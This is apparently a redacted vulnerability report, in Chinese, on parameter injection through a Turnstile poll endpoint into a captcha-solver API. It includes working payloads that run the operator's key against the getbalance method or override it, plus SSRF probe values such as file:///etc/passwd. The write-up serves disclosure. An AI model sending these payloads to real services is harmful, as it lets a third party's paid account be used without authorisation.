# 原理
#  服务端伪代码（curl 版本）大致是：
#    url = "https://api.<solver>/res.php?key=<OPERATOR_KEY>&action=get&id=" + id
#    curl(url)
#  id 未做 urlencode，攻击者传入  1&action=getbalance
#  实际请求变成：
#    .../res.php?key=<OPERATOR_KEY>&action=get&id=1&action=getbalance
#  重复参数后者覆盖前者 → 用运营方 key 调 getbalance。
#  传 1&key=0 则覆盖内嵌 key。

# ---- 实测（脱敏），全部无 Cookie ----
GET /api/turnstile/poll?action=auth&id=1 HTTP/1.1
Host: <HOST>
User-Agent: <UA>
->
HTTP/2 200
{"ok":false,"status":"error","error":"ERROR_WRONG_CAPTCHA_ID"}

GET /api/turnstile/poll?action=auth&id=1%26action%3Dgetbalance HTTP/1.1
Host: <HOST>
->
HTTP/2 200
{"ok":true,"status":"ready","token":"9.24867"}      # <- 运营方求解账户余额（保留两位以上小数）

GET /api/turnstile/poll?action=auth&id=1%26action%3Dgetbal HTTP/1.1
->
{"ok":false,"status":"error","error":"ERROR_EMPTY_METHOD"}   # 对照

GET /api/turnstile/poll?action=auth&id=1%26key%3D0 HTTP/1.1
->
{"ok":false,"status":"error","error":"ERROR_WRONG_USER_KEY"} # key 位被覆盖

GET /api/turnstile/poll?action=auth&id=1%202 HTTP/1.1
->
{"ok":false,"status":"error","error":"URL rejected: Malformed input to a URL function"}
# libcurl CURLUE_MALFORMED_INPUT：空格直接进 URL，证明未编码拼接

GET /api/turnstile/poll?action=auth&id=84453153412%23x HTTP/1.1
->
{"ok":false,"status":"error","error":"poll failed"}
# '#' 把 id 之后必需参数截断丢弃

# ---- 边界（证明不是任意 SSRF） ----
id=http://10.255.255.1:81/x   -> 与 id=1 基线逐字节相同，2s 内返回（真连接应超时）
id=http://127.0.0.1:1/x       -> 同上
id=file:///etc/passwd         -> 同上
id=..%2f..%2f                 -> 同上

# ---- 影响面 ----
# 可滥用运营方付费求解账户的任意 res.php 方法：
#   getbalance  读余额（已实测，只读）
#   get         读任务结果
#   add         建题（扣费，未执行）
# 报告口径：零凭据未授权调用第三方付费 API 账户 + 凭据（key 参数位）可被篡改。